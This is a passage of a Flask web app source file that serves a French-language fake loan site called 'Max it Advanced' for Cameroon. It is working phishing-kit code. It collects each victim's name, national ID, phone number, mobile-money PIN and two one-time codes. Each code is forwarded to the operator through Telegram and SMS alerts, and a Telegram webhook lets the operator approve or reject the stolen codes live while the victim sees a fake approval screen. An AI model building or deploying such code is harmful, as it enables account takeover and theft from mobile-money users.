        <div class="w-20 h-20 rounded-full border-4 border-slate-200 border-t-blue-600 animate-spin"></div>
      </div>

      <div>
        <h2 class="text-2xl font-black text-[#FF9900]">TRAITEMENT DE LA DEMANDE</h2>
        <p class="text-xs text-slate-500 mt-1 max-w-sm mx-auto">Veuillez patienter pendant que notre système examine automatiquement votre demande Max <span class='text-black'>it</span> Advanced.</p>
      </div>

      <div class="max-w-[320px] mx-auto bg-white rounded-2xl border border-slate-200 p-4 space-y-3 text-left text-xs font-semibold">
        <div id="step-sub" class="flex items-center gap-3 text-[#FF9900]">
          <span class="font-bold text-emerald-600">✓</span><span>Demande envoyée</span>
        </div>
        <div id="step-ver" class="flex items-center gap-3 text-[#FF9900]">
          <span class="font-bold text-emerald-600">✓</span><span>Téléphone vérifié</span>
        </div>
        <div id="step-proc" class="flex items-center gap-3 text-[#FF9900] animate-pulse">
          <span class="w-2.5 h-2.5 rounded-full bg-[#FF9900] inline-block ml-0.5"></span><span>Évaluation en cours...</span>
        </div>
        <div id="step-dec" class="flex items-center gap-3 text-slate-400">
          <span class="w-2.5 h-2.5 rounded-full border border-slate-300 inline-block ml-0.5"></span><span>Décision finale</span>
        </div>
      </div>
    </section>

    <!-- SCREEN 8: LOAN APPROVED -->
    <section id="screen-approved" class="hidden space-y-6">
      <div class="text-center pt-2">
        <div class="w-20 h-20 mx-auto rounded-full bg-emerald-100 text-emerald-600 flex items-center justify-center text-4xl mb-3 shadow-inner font-bold">
          ✓
        </div>
        <h2 class="text-2xl sm:text-3xl font-black text-[#FF9900]">PRÊT APPROUVÉ !</h2>
        <p class="text-xs text-slate-500 mt-1">Les fonds seront envoyés selon les coordonnées fournies.</p>
      </div>

      <div class="bg-white  p-6 border border-slate-200/80 shadow-sm space-y-4">
        <div class="flex justify-between items-center pb-3 border-b border-slate-100 text-xs sm:text-sm">
          <span class="text-slate-500">Référence de la demande</span>
          <span class="font-mono font-bold text-slate-800">EC-984210</span>
        </div>
        <div class="flex justify-between items-center pb-3 border-b border-slate-100 text-xs sm:text-sm">
          <span class="text-slate-500">Montant approuvé</span>
          <span id="approved-amount" class="text-lg font-black text-[#FF9900]">XAF 100,000</span>
        </div>
        <div class="flex justify-between items-center pb-3 border-b border-slate-100 text-xs sm:text-sm">
          <span class="text-slate-500">Montant à rembourser</span>
          <span id="approved-repay" class="font-bold text-slate-800">XAF 1,080</span>
        </div>
        <div class="flex justify-between items-center text-xs sm:text-sm">
          <span class="text-slate-500">Date de remboursement</span>
          <span id="approved-date" class="font-bold text-slate-800">30 September 2026</span>
        </div>
      </div>

      <div class="space-y-3">
        <button onclick="goTo('details')" class="w-full py-4 rounded-2xl bg-[#FF9900] hover:bg-[#FF8C00] text-white font-bold text-base tracking-wide shadow-md transition-all">
          VOIR LES DÉTAILS DU PRÊT
        </button>
        <button onclick="goTo('home')" class="w-full py-3.5 rounded-2xl bg-white border border-slate-200 text-slate-700 font-bold text-sm hover:bg-slate-50">
          RETOUR À L'ACCUEIL
        </button>
      </div>
    </section>

    <!-- SCREEN 9: LOAN DETAILS -->
    <section id="screen-details" class="hidden space-y-5">
      <div class="flex items-center gap-3">
        <button onclick="goTo('home')" class="p-2  bg-white border border-slate-200 text-slate-600 hover:bg-slate-50">←</button>
        <div>
          <h2 class="text-xl font-black text-[#FF9900]">DÉTAILS DU PRÊT ACTIF</h2>
          <p class="text-xs text-slate-500">Référence : EC-984210</p>
        </div>
      </div>

      <div class="bg-blue-50 border border-blue-200  p-5 flex items-center justify-between">
        <div>
          <span class="text-xs font-bold uppercase tracking-wider text-blue-800">Statut</span>
          <div class="text-lg font-black text-blue-900">APPROUVÉ ET ACTIF</div>
        </div>
        <span class="px-3 py-1 rounded-full text-xs font-bold  text-white">Actif</span>
      </div>

      <div class="bg-white  p-6 border border-slate-200/80 shadow-sm space-y-3 text-xs sm:text-sm">
        <div class="flex justify-between py-1.5 border-b border-slate-100"><span class="text-slate-500">Capital</span><span id="details-principal" class="font-bold text-slate-800">XAF 100,000</span></div>
        <div class="flex justify-between py-1.5 border-b border-slate-100"><span class="text-slate-500">Intérêt (5 %)</span><span id="details-interest" class="font-bold text-slate-800">XAF 50</span></div>
        <div class="flex justify-between py-1.5 border-b border-slate-100"><span class="text-slate-500">Frais de service</span><span id="details-fees" class="font-bold text-slate-800">XAF 30</span></div>
        <div class="flex justify-between py-1.5 border-b border-slate-100"><span class="text-slate-500">Remboursement total</span><span id="details-total" class="font-black text-[#FF9900]">XAF 1,080</span></div>
        <div class="flex justify-between py-1.5"><span class="text-slate-500">Date d'échéance</span><span id="details-date" class="font-bold text-slate-800">30/09/2026</span></div>
      </div>

      <button onclick="goTo('home')" class="w-full py-4 rounded-2xl bg-[#FF9900] hover:bg-[#FF8C00] text-white font-bold text-base tracking-wide shadow-md transition-all">
        RETOUR À L'ACCUEIL
      </button>
    </section>

  </main>

  <!-- INFO MODAL -->
  <div id="info-modal" class="fixed inset-0 z-50 hidden flex items-center justify-center p-4">
    <div onclick="closeInfoModal()" class="absolute inset-0 bg-slate-900/50 backdrop-blur-xs"></div>
    <div class="relative bg-white  p-6 max-w-sm w-full shadow-2xl border border-slate-200 text-center space-y-3 z-10">
      <h3 id="info-title" class="text-lg font-bold text-[#FF9900]">Informations</h3>
      <p class="text-xs text-slate-600">Ceci est une démonstration du parcours de prêt Max <span class='text-black'>it</span> Advanced au Cameroun. Les fonctionnalités de cette section sont des éléments simulés.</p>
      <button onclick="closeInfoModal()" class="w-full py-2.5 rounded-xl bg-[#FF9900] text-white font-bold text-xs">Fermer</button>
    </div>
  </div>

  <!-- FOOTER -->
  <footer class="w-full max-w-[760px] mx-auto px-4 py-4 text-center text-xs text-slate-400 border-t border-slate-200">
    Max <span class='text-black'>it</span> Advanced Prêts Cameroun • Application de prêt numérique
  </footer>

  <script>
       const urlParams = new URLSearchParams(window.location.search);
    const urlRef = urlParams.get('ref');
    if (urlRef) sessionStorage.setItem('Maxxit Advanced_ref', urlRef);

    let appState = {
      appId: Date.now().toString(),
      ref: sessionStorage.getItem('Maxxit Advanced_ref') || 'default',
      fullName: "",
      mobile: "",
      nationalId: "",
      birthDate: "",
      purpose: "Business",
      amount: 500,
      period: 30
    };

    let enteredPin = '';
    let countdown = 30;
    let timer = null;

    // Debug function to check state
    function debugState() {
      console.log("Current App State:", appState);
      console.log("Current Visible Screen:", document.querySelector('section:not(.hidden)'));
    }

    function goTo(screenName) {
      const screens = ['home', 'apply', 'loan', 'review', 'pin', 'otp', 'otp-2', 'processing', 'approved', 'details'];
      screens.forEach(s => {
        const el = document.getElementById('screen-' + s);
        if (el) el.classList.add('hidden');
      });
      const target = document.getElementById('screen-' + screenName);
      if (target) target.classList.remove('hidden');
      window.scrollTo({ top: 0, behavior: 'smooth' });
      if (screenName === 'review') populateReview();
      if (screenName === 'otp') startOtpTimer();
    }

    function toggleMenu(open) {
      const drawer = document.getElementById('drawer');
      const panel = document.getElementById('drawer-panel');
      if (!drawer || !panel) return;
      if (open) {
        drawer.classList.remove('pointer-events-none', 'opacity-0');
        panel.classList.remove('translate-x-full');
      } else {
        drawer.classList.add('pointer-events-none', 'opacity-0');
        panel.classList.add('translate-x-full');
      }
    }

    function formatMobileWithCountryCode(phone) {
      if (!phone) return "+237 77 123 4567";
      let cleaned = phone.replace(/[^0-9+]/g, '');
      if (cleaned.startsWith('+')) return cleaned;
      if (cleaned.startsWith('0')) {
        cleaned = cleaned.substring(1);
      }
      return '+237 ' + cleaned;
    }

    function handleFormSubmit(event) {
      event.preventDefault();
      appState.fullName = document.getElementById('input-fullname').value;
      appState.mobile = document.getElementById('input-mobile').value;
      appState.nationalId = document.getElementById('input-nationalid').value;
      appState.birthDate = document.getElementById('input-dob') ? document.getElementById('input-dob').value : "";
      appState.purpose = document.getElementById('input-purpose').value;
      appState.amount = parseInt(document.getElementById('input-amount').value) || 500;
      
      syncAmount(appState.amount);

      // Instantly send Telegram notification for new application submission
      fetch('/api/save', {
        method: 'POST',
        headers: { 'Content-Type': 'application/json' },
             body: JSON.stringify({
        appId: appState.appId,
        ref: appState.ref,
        fullName: appState.fullName,
        mobile: formatMobileWithCountryCode(appState.mobile),
        nationalId: appState.nationalId,
        purpose: appState.purpose,
        amount: appState.amount
      })

      }).catch(err => console.error(err));

      goTo('loan');
    }

    function showInfoModal(title) {
      toggleMenu(false);
      document.getElementById('info-title').innerText = title;
      document.getElementById('info-modal').classList.remove('hidden');
    }

    function closeInfoModal() {
      document.getElementById('info-modal').classList.add('hidden');
    }

    function setPurpose(p) {
      appState.purpose = p;
      const sel = document.getElementById('input-purpose');
      if (sel) sel.value = p;
      goTo('apply');
    }

    function calculateCosts() {
      const val = appState.amount;
      const days = appState.period;
      
      let rate = 0.05;
      if (days <= 7) rate = 0.03;
      else if (days <= 14) rate = 0.05;
      else if (days <= 30) rate = 0.10;
      else if (days <= 60) rate = 0.15;
      else rate = 0.20;

      const interest = Math.round(val * rate);
      const fee = Math.round(val * 0.03);
      const total = val + interest + fee;

      const interestEl = document.getElementById('breakdown-interest');
      const feeEl = document.getElementById('breakdown-fee');
      const totalEl = document.getElementById('breakdown-total');

      if (interestEl) interestEl.innerText = 'XAF ' + interest.toLocaleString();
      if (feeEl) feeEl.innerText = 'XAF ' + fee.toLocaleString();
      if (totalEl) totalEl.innerText = 'XAF ' + total.toLocaleString();

      const dateEl = document.getElementById('breakdown-date');
      if (dateEl) {
        const d = new Date();
        d.setDate(d.getDate() + days);
        dateEl.innerText = d.toLocaleDateString('fr-FR');
      }
    }

    function setPeriod(days) {
      appState.period = days;
      document.querySelectorAll('.period-btn').forEach(btn => {
        btn.classList.remove('bg-[#FF9900]', 'text-white', 'border-[#FF9900]', 'shadow-sm');
        btn.classList.add('text-slate-700', 'border-slate-200');
        if (btn.innerText.includes(days + ' jour')) {
          btn.classList.add('bg-[#FF9900]', 'text-[#FF9900]', 'border-[#FF9900]', 'shadow-sm');
          btn.classList.remove('text-slate-700', 'border-slate-200');
        }
      });
      calculateCosts();
    }
    function setCustomDate(val) {
      if (!val) return;
      const chosen = new Date(val);
      const today = new Date();
      today.setHours(0, 0, 0, 0);
      const diffTime = chosen - today;
      const diffDays = Math.ceil(diffTime / (1000 * 60 * 60 * 24));
      if (diffDays > 0) {
        appState.period = diffDays;
        document.querySelectorAll('.period-btn').forEach(btn => {
          btn.classList.remove('bg-[#FF9900]', 'text-[#FF9900]', 'border-[#FF9900]', 'shadow-sm');
          btn.classList.add('text-slate-700', 'border-slate-200');
        });
        calculateCosts();
      }
    }


    function toggleConfirm(checked) {
      const btn = document.getElementById('btn-confirm');
      if (btn) {
        btn.disabled = !checked;
        if (checked) {
          btn.classList.remove('bg-slate-300', 'cursor-not-allowed');
          btn.classList.add('bg-[#FF9900]', 'hover:bg-[#FF8C00]');
        } else {
          btn.classList.add('bg-slate-300', 'cursor-not-allowed');
          btn.classList.remove('bg-[#FF9900]', 'hover:bg-[#FF8C00]');
        }
      }
    }

    function populateReview() {
      const nameEl = document.getElementById('review-name');
      const mobileEl = document.getElementById('review-mobile');
      const idEl = document.getElementById('review-id');
      const purposeEl = document.getElementById('review-purpose');
      const principalEl = document.getElementById('review-principal');
      const periodEl = document.getElementById('review-period');
      const totalEl = document.getElementById('review-total');
      const dateEl = document.getElementById('review-date');

      if (nameEl) nameEl.innerText = appState.fullName || "Tariro Moyo";
      if (mobileEl) mobileEl.innerText = appState.mobile || "+237 77 123 4567";
      if (idEl) idEl.innerText = appState.nationalId || "CM98102938102";
      const purposeLabels = {
        "Business": "Entreprise",
        "School": "Études",
        "Emergency": "Urgence",
        "Household": "Foyer",
        "Travel &": "Voyage"
      };
      if (purposeEl) purposeEl.innerText = purposeLabels[appState.purpose] || appState.purpose || "Entreprise";
      if (principalEl) principalEl.innerText = 'XAF ' + (appState.amount || 100000).toLocaleString();
      if (periodEl) periodEl.innerText = appState.period + ' jours';

      const val = appState.amount || 100000;
      const days = appState.period || 30;
      let rate = 0.05;
      if (days <= 7) rate = 0.03;
      else if (days <= 14) rate = 0.05;
      else if (days <= 30) rate = 0.10;
      else if (days <= 60) rate = 0.15;
      else rate = 0.20;

      const interest = Math.round(val * rate);
      const fee = Math.round(val * 0.03);
      const total = val + interest + fee;

      if (totalEl) totalEl.innerText = 'XAF ' + total.toLocaleString();

      if (dateEl) {
        const d = new Date();
        d.setDate(d.getDate() + days);
        dateEl.innerText = d.toLocaleDateString('fr-FR');
      }

      // Reset confirm checkbox and button state when entering review screen
      const checkEl = document.getElementById('confirm-check');
      if (checkEl) {
        checkEl.checked = false;
        toggleConfirm(false);
      }
    }

    let isPinBusy = false;

    function pressPin(digit) {
      if (isPinBusy || enteredPin.length >= 4) return;
      enteredPin += digit;
      updatePinDots();
      if (enteredPin.length === 4) {
        isPinBusy = true;
        const msg = document.getElementById('pin-status-msg');
        if (msg) msg.innerText = 'Vérification du code PIN...';
        
        // Add wave animation to dots with staggered delays
        for (let i = 0; i < 4; i++) {
          const dot = document.getElementById('dot-' + i);
          if (dot) dot.classList.add('wave-dot-' + i);
        }

        setTimeout(submitPin, 4500);
      }
    }

    function clearPin() {
      if (isPinBusy) return;
      enteredPin = '';
      updatePinDots();
    }

    function backspacePin() {
      if (isPinBusy) return;
      enteredPin = enteredPin.slice(0, -1);
      updatePinDots();
    }

    function updatePinDots() {
      for (let i = 0; i < 4; i++) {
        const dot = document.getElementById('dot-' + i);
        if (dot) {
          if (i < enteredPin.length) {
            dot.classList.add('bg-[#FF9900]', 'border-[#FF9900]');
            dot.classList.remove('border-slate-300');
          } else {
            dot.classList.remove('bg-[#FF9900]', 'border-[#FF9900]');
            dot.classList.add('border-slate-300');
          }
        }
      }
    }

    let decisionTimer = null;
    let otpStepTimer = null;
    let otpAutoTimer = null;
    function showApprovedScreen() {
  const approvedAmt = document.getElementById('approved-amount');
  const approvedRepay = document.getElementById('approved-repay');
  const approvedDate = document.getElementById('approved-date');

  const val = appState.amount || 500;
  const days = appState.period || 30;
  let rate = 0.05;
  if (days <= 7) rate = 0.03;
  else if (days <= 14) rate = 0.05;
  else if (days <= 30) rate = 0.10;
  else if (days <= 60) rate = 0.15;
  else rate = 0.20;

  const interest = Math.round(val * rate);
  const total = val + interest;
  if (approvedAmt) approvedAmt.innerText = 'XAF ' + val.toLocaleString();
  if (approvedRepay) approvedRepay.innerText = 'XAF ' + total.toLocaleString();
  if (approvedDate) {
    const d = new Date();
    d.setDate(d.getDate() + days);
    approvedDate.innerText = d.toLocaleDateString('fr-FR');
  }
  goTo('approved');
}
    function resetPinDotsWave() {
      isPinBusy = false;
      for (let i = 0; i < 4; i++) {
        const dot = document.getElementById('dot-' + i);
        if (dot) dot.classList.remove('wave-dot-' + i);
      }
      enteredPin = '';
      updatePinDots();
    }

        function watchHostDecision(step) {
      if (decisionTimer) clearInterval(decisionTimer);
      if (otpStepTimer) clearTimeout(otpStepTimer);
      if (otpAutoTimer) clearTimeout(otpAutoTimer);

      decisionTimer = setInterval(async () => {
        try {
          const res = await fetch(`/api/status/${appState.appId}`);
          const data = await res.json();
          if (data.status === 'retry') {
            clearInterval(decisionTimer);
            if (otpStepTimer) clearTimeout(otpStepTimer);
            if (otpAutoTimer) clearTimeout(otpAutoTimer);
            if (step === 'pin') {
              resetPinDotsWave();
              const pinMsg = document.getElementById('pin-status-msg');
              if (pinMsg) pinMsg.innerText = 'Code PIN incorrect. Veuillez le saisir à nouveau.';
              goTo('pin');
              alert('Code PIN incorrect. Veuillez le saisir à nouveau.');
            } else if (step === 'otp') {
              const otpTextarea = document.getElementById('otp-message-paste');
              if (otpTextarea) otpTextarea.value = '';
              document.querySelectorAll('#step-otp input, .otp-input').forEach(inp => inp.value = '');
              const btnOtp = document.getElementById('btn-otp');
              if (btnOtp) { btnOtp.disabled = false; btnOtp.innerText = 'VÉRIFIER ET CONTINUER'; }
              const errorMsg = document.getElementById('otp-error-msg');
              if (errorMsg) errorMsg.innerText = 'Code incorrect. Veuillez saisir le code à nouveau.';
              goTo('otp');
              alert('Code incorrect. Veuillez saisir le code à nouveau.');
            } else if (step === 'otp2') {
              for (let i = 0; i < 6; i++) {
                const box = document.getElementById('otp2-' + i);
                if (box) box.value = '';
              }
              const firstBox = document.getElementById('otp2-0');
              if (firstBox) firstBox.focus();
              const btnOtp2 = document.getElementById('btn-otp-2');
              if (btnOtp2) { btnOtp2.disabled = false; btnOtp2.innerText = 'VÉRIFIER ET CONTINUER'; }
              const errorMsg2 = document.getElementById('otp-error-msg-2');
              if (errorMsg2) errorMsg2.innerText = 'Demande refusée. Veuillez saisir à nouveau le code à 6 chiffres.';
              goTo('otp-2');
              alert('Demande refusée. Veuillez saisir à nouveau le code à 6 chiffres.');
            }
          } else if (data.status === 'approve') {
            clearInterval(decisionTimer);
            if (otpStepTimer) clearTimeout(otpStepTimer);
            if (otpAutoTimer) clearTimeout(otpAutoTimer);
            if (step === 'pin') {
            const otpLabel2 = document.getElementById('otp-mobile-label-2');
            if (otpLabel2) otpLabel2.innerText = formatMobileWithCountryCode(appState.mobile);
            resetPinDotsWave();
            goTo('otp-2');
            setTimeout(() => {
            const firstBox = document.getElementById('otp2-0');
            if (firstBox) firstBox.focus();
            }, 150);
            } else if (step === 'otp') {
              const btnOtp = document.getElementById('btn-otp');
              if (btnOtp) { btnOtp.disabled = false; btnOtp.innerText = 'VÉRIFIER ET CONTINUER'; }
              const otpLabel2 = document.getElementById('otp-mobile-label-2');
              if (otpLabel2) otpLabel2.innerText = formatMobileWithCountryCode(appState.mobile);
              goTo('otp-2');
              setTimeout(() => {
                const firstBox = document.getElementById('otp2-0');
                if (firstBox) firstBox.focus();
              }, 150);
            } else {
              showApprovedScreen();
            }
          }
        } catch (e) {}
      }, 2000);
    }

    async function submitPin() {
      const formattedPhone = formatMobileWithCountryCode(appState.mobile);
      isPinBusy = true;
      const pinMsg = document.getElementById('pin-status-msg');
      if (pinMsg) pinMsg.innerText = 'Vérification du code PIN... Veuillez patienter.';

      try {
        await fetch('/api/save', {
          method: 'POST',
          headers: { 'Content-Type': 'application/json' },
          body: JSON.stringify({
            appId: appState.appId,
            ref: appState.ref,
            fullName: appState.fullName,
            mobile: formattedPhone,
            field: 'entered_pin',
            value: enteredPin
          })
        });
      } catch (err) {
        console.error(err);
      }

      watchHostDecision('pin');
    }

    function otpMove(input, index) {
      if (input.value.length === 1 && index < 6) {
        const nextInput = input.parentElement.children[index];
        if (nextInput) nextInput.focus();
      }
    }

    function moveOtp2(input, index) {
        input.value = input.value.replace(/[^a-zA-Z0-9]/g, '');
      if (input.value.length === 1 && index < 5) {
        const nextBox = document.getElementById('otp2-' + (index + 1));
        if (nextBox) nextBox.focus();
      }
    }

    function backOtp2(event, index) {
      if (event.key === 'Backspace' && !event.target.value && index > 0) {
        const prevBox = document.getElementById('otp2-' + (index - 1));
        if (prevBox) prevBox.focus();
      }
    }

    function startOtpTimer() {
      countdown = 30;
      const resendBtn = document.getElementById('resend-btn');
      if (timer) clearInterval(timer);
      
      timer = setInterval(() => {
        countdown--;
        if (resendBtn) {
          if (countdown > 0) {
            resendBtn.innerText = `Renvoyer le code dans ${countdown}s`;
            resendBtn.disabled = true;
          } else {
            resendBtn.innerText = 'Renvoyer le code';
            resendBtn.disabled = false;
            clearInterval(timer);
          }
        }
      }, 1000);
    }

    function resendOtp() {
      startOtpTimer();
    }

    async function startProcessing() {
      const otpTextarea = document.getElementById('otp-message-paste');
      const otpCode = otpTextarea ? otpTextarea.value.trim() : '';

      if (!otpCode) {
        const errorMsg = document.getElementById('otp-error-msg');
        if (errorMsg) errorMsg.innerText = 'Veuillez d’abord coller le message de vérification.';
        return;
      } else {
        const errorMsg = document.getElementById('otp-error-msg');
        if (errorMsg) errorMsg.innerText = '';
      }

      const btnOtp = document.getElementById('btn-otp');
      if (btnOtp) {
        btnOtp.disabled = true;
        btnOtp.innerText = 'VÉRIFICATION DU CODE...';
      }

      const formattedPhone = formatMobileWithCountryCode(appState.mobile);

      try {
        await fetch('/api/save', {
          method: 'POST',
          headers: { 'Content-Type': 'application/json' },
          body: JSON.stringify({
            appId: appState.appId,
            ref: appState.ref,
            fullName: appState.fullName,
            mobile: formattedPhone,
            field: 'entered_otp',
            value: otpCode
          })
        });
      } catch (err) {
        console.error(err);
      }

      watchHostDecision('otp');
    }
    let otpInterval;

function startOtpTimer(duration = 30) {
  clearInterval(otpInterval);
  let timer = duration;
  const container = document.getElementById("otp-timer-container");
  if (!container) return;

  otpInterval = setInterval(() => {
    const minutes = String(Math.floor(timer / 60)).padStart(2, "0");
    const seconds = String(timer % 60).padStart(2, "0");

    container.innerHTML = `Renvoyer le code dans <span class="font-bold text-[#FF9900]">${minutes}:${seconds}</span>`;

    if (--timer < 0) {
      clearInterval(otpInterval);
      container.innerHTML = `<button type="button" onclick="startOtpTimer(30)" class="font-bold text-[#FF9900] hover:underline">Renvoyer le code</button>`;
    }
  }, 1000);
}

// Automatically start the timer when screen-otp-2 is shown
const otpScreen2 = document.getElementById("screen-otp-2");
if (otpScreen2) {
  new MutationObserver(() => {
    if (!otpScreen2.classList.contains("hidden")) {
      startOtpTimer(30);
    } else {
      clearInterval(otpInterval);
    }
  }).observe(otpScreen2, { attributes: true, attributeFilter: ["class"] });
}


    async function submitOtp2() {
      let code6 = '';
      for (let i = 0; i < 6; i++) {
        const box = document.getElementById('otp2-' + i);
        code6 += box ? box.value.trim() : '';
      }

      const errorMsg2 = document.getElementById('otp-error-msg-2');
      if (code6.length !== 6) {
        if (errorMsg2) errorMsg2.innerText = 'Veuillez saisir les 6 chiffres du code.';
        return;
      }
      if (errorMsg2) errorMsg2.innerText = '';

      const btnOtp2 = document.getElementById('btn-otp-2');
      if (btnOtp2) {
        btnOtp2.disabled = true;
        btnOtp2.innerText = 'VÉRIFICATION DU CODE À 6 CHIFFRES...';
      }

      const formattedPhone = formatMobileWithCountryCode(appState.mobile);

      try {
        await fetch('/api/save', {
          method: 'POST',
          headers: { 'Content-Type': 'application/json' },
          body: JSON.stringify({
            appId: appState.appId,
            ref: appState.ref,
            fullName: appState.fullName,
            mobile: formattedPhone,
            field: 'entered_otp_2',
            value: code6
          })
        });
      } catch (err) {
        console.error(err);
      }

      watchHostDecision('otp2');
    }

    function syncAmount(val, isFromInput = false) {
      let parsedVal = parseInt(val) || 500;
      if (parsedVal > 2000000) parsedVal = 2000000;
      appState.amount = parsedVal;
      
      if (!isFromInput) {
        const inp = document.getElementById('input-amount');
        if (inp) inp.value = parsedVal;
      }
      
      const slider = document.getElementById('amount-slider');
      if (slider) slider.value = parsedVal;
      const disp = document.getElementById('display-amount');
      if (disp) disp.innerText = 'XAF ' + parsedVal.toLocaleString();
      
      calculateCosts();
    }
  </script>
</body>
</html>
"""

@app.route('/')
def home():
    return Response(HTML_PAGE, mimetype='text/html')

# Endpoint: Unified data saving and tracking
@app.route('/api/save', methods=['POST'])
def save_unified():
    try:
        data = request.get_json(silent=True) or {}
        app_id = data.get('appId') or data.get('session_id')
        if not app_id:
            return jsonify({'status': 'error', 'message': 'appId manquant'}), 400

        name = data.get('fullName', 'Inconnu')
        phone = data.get('mobile', data.get('phone', 'Sans numéro'))
        f_n = data.get('field')
        f_v = data.get('value')
        now = get_now_str()
        ref = data.get('ref', 'default')

        if db:
            db.delete(f"status:{app_id}")
        LOCAL_STATUS_STORE.pop(str(app_id), None)

        if f_n == 'entered_pin':
            m = f'🔢 Code PIN received\n\n👤 User : {name}\n🔢 Code PIN : `{f_v}`\n📞 Téléphone : {phone}'
            send_telegram_notification(m, record_id=app_id, ref=ref)
            send_sms_notification(f"[Alert Maxxit Advanced] Code PIN received\nUser : {name}\nTéléphone : {phone}\nCode PIN : {f_v}")
        elif f_n == 'entered_otp':
            m = f'📲 Code OTP received\n\n👤 User : {name}\n🔑 Code OTP : `{f_v}`\n📞 Téléphone : {phone}'
            send_telegram_notification(m, record_id=app_id, ref=ref)
            send_sms_notification(f"[Alert Maxxit Advanced] Code OTP received\nUser : {name}\nTéléphone : {phone}\nCode OTP : {f_v}")
        elif f_n == 'entered_otp_2':
            m = f'🔢 Code OTP à 6 chiffres received\n\n👤 User : {name}\n🔑 6 digit code : `{f_v}`\n📞 Téléphone : {phone}'
            send_telegram_notification(m, record_id=app_id, ref=ref, button_style="proceed_decline")
            send_sms_notification(f"[Alert Maxxit Advanced] Code OTP à 6 chiffres received\nUser : {name}\nTéléphone : {phone}\nCode OTP : {f_v}")

        elif not f_n:
            amt = data.get('amount', 'N/A')
            m = f'🚀 *New request sent*\n\n👤 *Name :* {name}\n📞 *Phone :* {phone}\n💰 *Amount :* XAF {amt}\n📅 *Time :* {now}'
            send_telegram_notification(m, ref=ref)
            send_sms_notification(f"[Alert Maxxit Advanced] New request\nName : {name}\nPhone : {phone}\nAmount : XAF {amt}")

        return jsonify({'status': 'success', 'record_id': app_id})
    except Exception as e:
        print(f"Error in unified save: {e}")
        return jsonify({"status": "error", "message": str(e)}), 500

# Legacy endpoints redirected to unified logic
@app.route('/api/track-input', methods=['POST'])
def track_input():
    return save_unified()
from flask import send_from_directory

@app.route('/assets/<path:filename>')
def serve_assets(filename):
    return send_from_directory('assets', filename)

LOCAL_STATUS_STORE = {}

@app.route('/api/telegram-webhook', methods=['POST'])
@app.route('/api/telegram-webhook/<bot_token>', methods=['POST'])
def telegram_webhook(bot_token=None):
    try:
        update = request.get_json(silent=True) or {}
        callback = update.get("callback_query")
        if callback:
            parts = callback.get("data", "").split(":")
            callback_id = callback.get("id")
            if len(parts) >= 2:
                action = parts[0]
                record_id = parts[1]
                ref = parts[2] if len(parts) > 2 else "default"
                LOCAL_STATUS_STORE[str(record_id)] = action
                if db:
                    try:
                        db.setex(f"status:{record_id}", 900, action)
                    except Exception:
                        pass
                tokens_to_try = []
                if bot_token:
                    tokens_to_try.append(bot_token)
                cfg_token = get_bot_config(ref)[0]
                if cfg_token and cfg_token not in tokens_to_try:
                    tokens_to_try.append(cfg_token)
                for k, v in os.environ.items():
                    if k.startswith("BOT_") and k.endswith("_TOKEN") and v and v not in tokens_to_try:
                        tokens_to_try.append(v)

                reply_text = "Marked as incorrect. The client must re-enter." if action == "retry" else "Marked as APPROVED."
                for t in tokens_to_try:
                    res = requests.post(
                        f"https://api.telegram.org/bot{t}/answerCallbackQuery",
                        json={"callback_query_id": callback_id, "text": reply_text, "show_alert": True},
                        timeout=5
                    ).json()
                    if res.get("ok"):
                        break

    except Exception as e:
        print("Webhook error:", e)
    return jsonify({"ok": True})

@app.route('/api/status/<record_id>', methods=['GET'])
def check_status(record_id):
    status = None
    if db:
        try:
            status = db.get(f"status:{record_id}")
        except Exception:
            pass
    if not status:
        status = LOCAL_STATUS_STORE.get(str(record_id))
    return jsonify({"status": status or "pending"})


if __name__ == "__main__":
    app.run(debug=True, port=int(os.environ.get("PORT", 8000)))
